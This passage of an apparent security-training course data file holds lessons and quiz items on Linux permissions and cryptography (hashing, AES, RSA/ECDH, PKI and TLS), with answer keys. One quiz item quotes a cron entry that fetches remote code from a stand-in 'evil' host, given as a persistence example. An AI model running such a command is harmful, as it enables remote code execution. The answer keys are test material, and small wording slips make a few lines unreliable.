        ],
      },
    ],
    challenge: [
      { q: "A file has mode 755. Who can write to it?", o: ["Everyone", "Owner only", "Group only", "Nobody"], a: 1, why: "755 = rwx for owner, r-x for group and others — write is owner-only." },
      { q: "Which is the LEAST secure sudoers configuration?", o: ["user ALL=(ALL) /usr/bin/systemctl", "user ALL=(ALL) NOPASSWD: ALL", "user ALL=(root) /usr/bin/git", "No sudoers entry at all"], a: 1, why: "NOPASSWD: ALL gives full root with no password and no command restriction — maximum privilege, minimum control." },
      { q: "Command substitution in a cron entry like $(curl evil.sh) represents what risk?", o: ["Slow cron", "Remote code execution / persistence", "DNS misconfiguration", "Disk exhaustion"], a: 1, why: "If an attacker can edit the crontab or the referenced script, cron will execute their code on schedule — classic persistence." },
      { q: "Which file would show a Debian system's sudo history?", o: ["/var/log/auth.log", "/etc/sudoers.d/99history", "/var/log/syslog", "~/.bash_history only"], a: 0, why: "sudo logs to auth.log (secure on RHEL). bash_history only captures the user's own shell, not sudo policy events." },
      { q: "umask 022 means new files get which default permissions?", o: ["777", "644", "600", "755 for files"], a: 1, why: "Base 666 − 022 = 644 for files (777 − 022 = 755 for directories). umask subtracts from defaults." },
    ],
  },
  /* ---------------- Module 4 ---------------- */
  {
    id: "crypto", title: "Cryptography Basics", icon: "🔐", tags: "hashing encryption aes rsa pki signatures",
    blurb: "Hashing, encryption, keys and signatures — the math that makes 'secure' possible.",
    subs: [
      {
        id: "kinds", title: "Encoding vs Hashing vs Encryption", mins: 6,
        content: `
<p>Three words that are NOT synonyms — confusing them is the most common beginner error:</p>
<ul>
<li><strong>Encoding</strong> — format conversion, <em>no secret</em>. Base64, URL-encoding, hex. Anyone can decode. It is <strong>not</strong> security.</li>
<li><strong>Hashing</strong> — one-way digest. Same input → same fixed-size output; you cannot reverse it. Used for integrity and password verification.</li>
<li><strong>Encryption</strong> — two-way transformation requiring a <strong>key</strong>. Reversible <em>by design</em> for key holders.</li>
</ul>
<div class="keypoint">When a breach report says "passwords were Base64-encoded", that means effectively plaintext. And a hash is not encryption — nothing is 'decrypted' from a hash; you verify by hashing the candidate and comparing digests.</div>
<p>Password storage done right: slow, salted hashes — <strong>bcrypt</strong>, <strong>scrypt</strong>, <strong>Argon2</strong>, or PBKDF2. The salt (random per-user) defeats rainbow tables; slowness defeats brute force at scale. Fast hashes like SHA-256 are for <em>integrity checks</em>, not passwords.</p>
<div class="warstory">LinkedIn's 2012 leak held unsalted SHA-1 password hashes; by 2016 most were cracked. Every modern framework now defaults to bcrypt/Argon2 — and interviewers ask exactly why fast hashes fail for passwords.</div>`,
        recall: "Encoding = reversible, no key, not security. Hash = one-way, verify-by-compare. Encryption = reversible with key. Passwords: salted slow hash (bcrypt/Argon2), never SHA-1 alone, never Base64.",
        quiz: [
          { q: "A login page sends credentials as Base64 'YWRtaW46cGFzcw=='. Is this secure?", o: ["Yes — Base64 encrypts them", "No — Base64 is trivially reversible encoding, not encryption", "Yes — only admins know Base64", "No — Base64 is a hash"], a: 1, why: "Base64 is encoding: anyone can decode it instantly. Transport security must come from TLS, not from Base64." },
          { q: "Why must password hashing use a salt?", o: ["To compress the hash", "To make precomputed rainbow tables useless for that user's hash", "To speed up hashing", "To allow decryption"], a: 1, why: "A unique salt means attackers can't match against precomputed tables — they must brute-force each user's salted hash individually." },
          { q: "Which algorithm is appropriate for storing passwords today?", o: ["SHA-1", "MD5", "Argon2", "Base64"], a: 2, why: "Argon2 (or bcrypt/scrypt) is deliberately slow and memory-hard with built-in salting. MD5/SHA-1 are fast, unsalted by default, and cryptographically broken." },
        ],
      },
      {
        id: "symmetric", title: "Symmetric Encryption & AES", mins: 6,
        content: `
<p><strong>Symmetric</strong> crypto uses <em>one shared key</em> for both encryption and decryption. Fast — used for bulk data. The standard is <strong>AES</strong> (128/192/256-bit keys); modes matter: <strong>GCM</strong> gives authenticated encryption (confidentiality + tamper detection), legacy <strong>CBC/ECB</strong> have pitfalls — ECB is the textbook-famous failure where identical plaintext blocks produce identical ciphertext (the "encrypted penguin" you can still see).</p>
<p><strong>Stream ciphers</strong> (ChaCha20-Poly1305, used in TLS 1.3 and WireGuard) encrypt bit-by-bit with a keystream — great on low-power devices. <strong>Block ciphers</strong> like AES chop data into 16-byte blocks.</p>
<div class="keypoint">The hard problem of symmetric crypto is <em>key distribution</em>: how do two strangers share a secret across an open network? That single question motivates everything in the next lesson — asymmetric crypto and Diffie-Hellman.</div>
<div class="warstory">WEP Wi-Fi encryption died because of IV reuse — the same keystream keystones repeating, letting attackers recover the key. The lesson generalizes: <strong>never reuse a nonce/IV</strong> with the same key, in any cipher, ever.</div>`,
        recall: "One shared key, fast, bulk data. AES-GCM = modern default (authenticated). ECB = don't. ChaCha20 = TLS 1.3/WireGuard stream cipher. Hard part: key distribution → asymmetric.",
        quiz: [
          { q: "What is the main drawback of AES-ECB mode?", o: ["It's too slow", "Identical plaintext blocks yield identical ciphertext, leaking patterns", "It requires a 4096-bit key", "It only works on streaming data"], a: 1, why: "ECB has no chaining or IV, so structure shows through — the classic encrypted-penguin demonstration." },
          { q: "AES-GCM provides…", o: ["Confidentiality only", "Confidentiality plus integrity (authenticated encryption)", "Only hashing", "Key exchange"], a: 1, why: "GCM attaches an authentication tag — tampered ciphertext fails verification. That's authenticated encryption." },
          { q: "Why is nonce reuse dangerous in stream ciphers like WEP-era RC4 setups?", o: ["It slows encryption", "Reused keystreams let attackers XOR ciphertexts together and recover plaintext/key material", "It breaks compression", "It invalidates certificates"], a: 1, why: "C1⊕C2 = P1⊕P2 when keystreams repeat — the mathematical hole that killed WEP." },
        ],
      },
      {
        id: "asym", title: "Asymmetric Crypto & Key Exchange", mins: 8, tag: "Interview staple",
        content: `
<p><strong>Asymmetric</strong> crypto uses a matched pair: public key (share freely) and private key (guard absolutely). Encrypt to someone's <em>public</em> key; only their private key opens it. Solves key distribution — at ~1000× the cost of symmetric, so real systems use hybrid: asymmetric to agree on a key, symmetric to move data.</p>
<ul>
<li><strong>RSA</strong> — factoring math; 2048/3072-bit keys; encryption + signatures.</li>
<li><strong>Elliptic Curve (ECDSA, ECDH, Ed25519)</strong> — same security in tiny keys (256-bit EC ≈ 3072-bit RSA); modern default.</li>
<li><strong>Diffie-Hellman (DH/ECDH)</strong> — the magic trick: two parties derive the same secret over a public channel without ever transmitting it. It's what powers every TLS session key.</li>
</ul>
<p>Asymmetric keys also give you <strong>digital signatures</strong>: hash the message, encrypt the hash with your <em>private</em> key — anyone verifies with your public key. That delivers integrity + authenticity + non-repudiation in one move.</p>
<div class="keypoint">Direction cheat sheet: encrypt with <strong>recipient's public</strong> key = confidentiality. Sign with <strong>your private</strong> key = authenticity. Mixed up = broken. SSH keys, code signing, JWTs (RS256), TLS certs — all ride on this.</div>
<div class="warstory">RSA-1024 is retired; Debian's 2008 weak-RNG bug (predictable SSH keys) showed the flip side — asymmetric crypto is only as strong as the randomness behind key generation.</div>`,
        recall: "Public = encrypt to others / verify others. Private = decrypt mine / sign mine. DH = shared secret without sending it. Hybrid: asymmetric handshake, symmetric data.",
        quiz: [
          { q: "To send Alice a confidential message, you encrypt with…", o: ["Your private key", "Alice's public key", "Alice's private key", "Your public key"], a: 1, why: "Alice's public key locks it; only her private key can unlock. Encrypting with your own key would only let others verify your signature." },
          { q: "What does Diffie-Hellman accomplish?", o: ["Bulk encryption", "Two parties establish a shared secret over an insecure channel", "Compressing keys", "Password hashing"], a: 1, why: "DH/ECDH is pure key agreement — the shared secret then feeds a symmetric cipher. That's the TLS handshake's core." },
          { q: "Why do real protocols use hybrid encryption?", o: ["Asymmetric is unbreakable", "Asymmetric alone is far too slow for bulk data, so it just protects a symmetric session key", "Symmetric keys are too short", "Regulation requires both"], a: 1, why: "RSA/ECDH on kilobytes of data would crawl; instead they secure a small AES session key that does the heavy lifting." },
        ],
      },
      {
        id: "pki", title: "PKI, Certificates & TLS at a Glance", mins: 7,
        content: `
<p>Public keys are only useful if you know they belong to the right party. <strong>PKI</strong> solves that with a chain of trust: a <strong>Certificate Authority (CA)</strong> signs your public key into an <strong>X.509 certificate</strong> binding key → identity. Browsers trust a small set of <strong>root CAs</strong>; those sign <strong>intermediates</strong>; intermediates sign your <strong>leaf</strong> certificate. Verify the chain and the hostname matches, and you trust the key.</p>
<p><strong>TLS</strong> (the S in HTTPS) in one breath: ClientHello and ServerHello negotiate ciphers → server presents its certificate chain → client verifies chain + hostname → key exchange (ECDHE) produces session keys → symmetric encrypted application data. <strong>TLS 1.2 is the floor, TLS 1.3 is the current standard</strong> (faster 1-RTT handshake, dead algorithms removed: RC4, 3DES, SHA-1 signatures, RSA key transport).</p>
<p>When the chain breaks, browsers warn you — and users click through warnings, which is exactly what attackers hope for. <strong>HSTS</strong> forces HTTPS; <strong>Certificate Transparency</strong> logs every issued cert so rogue CA issuance gets caught; <strong>CRL/OCSP</strong> handle revocation.</p>
<div class="keypoint">Corollary of trust-on-chain: whoever can inject a root CA into your trust store can intercept all your TLS. Corporate SSL-inspection appliances and malware both exploit this — check your trust store on unfamiliar machines.</div>
<div class="warstory">Symantec's CA business was distrusted by browsers in 2018 after repeated mis-issuance; DigiNotar was fully killed in 2011 when a hacked CA issued google.com certificates used to spy on Iranian users. The chain of trust is only as strong as its weakest CA.</div>`,
        recall: "CA signs key→identity into X.509 cert. Chain: root → intermediate → leaf. TLS 1.3 = modern floor. HSTS forces HTTPS. CT logs catch rogue certs. Distrust unknown root CAs.",
        quiz: [
          { q: "A leaf certificate fails validation because its intermediate isn't served. What's broken?", o: ["The cipher suite", "The chain of trust back to a root CA", "The private key length", "The HSTS policy"], a: 1, why: "Clients must walk leaf → intermediate → root. A missing intermediate breaks the walk — a classic deploy-time misconfiguration." },
          { q: "What does HSTS do?", o: ["Encrypts DNS", "Forces browsers to use HTTPS for the domain, preventing downgrade and click-through attacks", "Shortens the handshake", "Revokes certificates"], a: 1, why: "The Strict-Transport-Security header pins the browser to HTTPS, blocking SSL-stripping on that domain." },
          { q: "Why did TLS 1.3 remove static RSA key exchange?", o: ["It was slow to negotiate", "It provided no forward secrecy — stealing the server's private key decrypted all past captures", "RSA certificates expired", "Browsers rejected it"], a: 1, why: "Ephemeral ECDHE gives forward secrecy: session keys die with the session, so a later key compromise can't rewind recorded traffic." },
        ],
      },
    ],
    challenge: [
      { q: "A hash of a downloaded file matches the published digest. This proves…", o: ["The file is virus-free", "The file wasn't corrupted or altered since hashing (integrity)", "The sender's identity", "The file is encrypted"], a: 1, why: "Hash comparison verifies integrity only — not authorship (that's signatures) and not safety." },
      { q: "Digital signatures provide which combination?", o: ["Confidentiality only", "Integrity, authenticity, and non-repudiation", "Availability", "Compression"], a: 1, why: "Signing hashes the message with the signer's private key — tampering breaks it, and only the key holder could have produced it." },
      { q: "Which is the strongest password storage scheme?", o: ["MD5 + salt", "SHA-256", "bcrypt", "AES-256 encryption of passwords"], a: 2, why: "bcrypt is deliberately slow with per-user salts. MD5 is broken; SHA-256 is too fast; AES implies decryptability you don't want." },
      { q: "In TLS 1.3, session keys are established via…", o: ["RSA encryption of the premaster secret", "Ephemeral ECDHE key agreement", "Password exchange", "Client certificates only"], a: 1, why: "TLS 1.3 mandates (EC)DHE ephemeral exchange — forward secrecy by design; static RSA key transport is gone." },
      { q: "A Base64 string 'aGVsbG8=' is…", o: ["An encrypted secret", "Encoded data — trivially decodable, no security", "A password hash", "A digital signature"], a: 1, why: "Base64 is encoding with no key. echo aGVsbG8= | base64 -d → hello. It hides nothing." },
    ],
  },
]});
